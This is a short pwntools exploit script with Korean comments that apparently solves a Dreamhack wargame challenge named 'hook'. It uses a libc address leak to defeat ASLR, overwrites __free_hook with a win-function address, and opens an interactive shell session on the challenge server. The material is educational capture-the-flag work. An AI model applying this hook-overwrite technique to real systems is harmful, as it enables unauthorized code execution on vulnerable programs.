from pwn import *

#p = process("./hook")
p = remote("host8.dreamhack.games", 13916)
e = ELF("./hook")
libc = ELF("libc-2.23.so")

# Libc Base 주소 구하기 (ASLR 우회)
p.recvuntil(b"stdout: ")
stdout = int(p.recvline(), 16)

# stdout의 실제 주소에서 libc 내부의 오프셋을 빼서 시작 주소를 찾음
libc_base = stdout - libc.symbols["_IO_2_1_stdout_"]
print(f"[+] Libc Base: {hex(libc_base)}")

# 입력할 데이터 크기 전달
# long *ptr이므로 ptr[0], ptr[1]을 채우기 위해 최소 16바이트가 필요하다
p.sendlineafter(b"Size: ", b"16")

# hook
# win_addr
hook = libc_base + libc.symbols["__free_hook"]
win_addr = 0x400a11 

print(f"[+] __free_hook: {hex(hook)}")
print(f"[+] Target Addr: {hex(win_addr)}")

# 페이로드 구성 및 전송
# *(long *)ptr = *(ptr + 1) 연산에 의해
# ptr[0] 위치에 있는 주소(__free_hook)에 ptr[1] 값(win_addr)이 써진다
payload = p64(hook) + p64(win_addr)
p.sendlineafter(b"Data: ", payload)

# 프로그램이 마지막에 free()를 호출하는 순간 __free_hook이 작동한다
p.interactive()
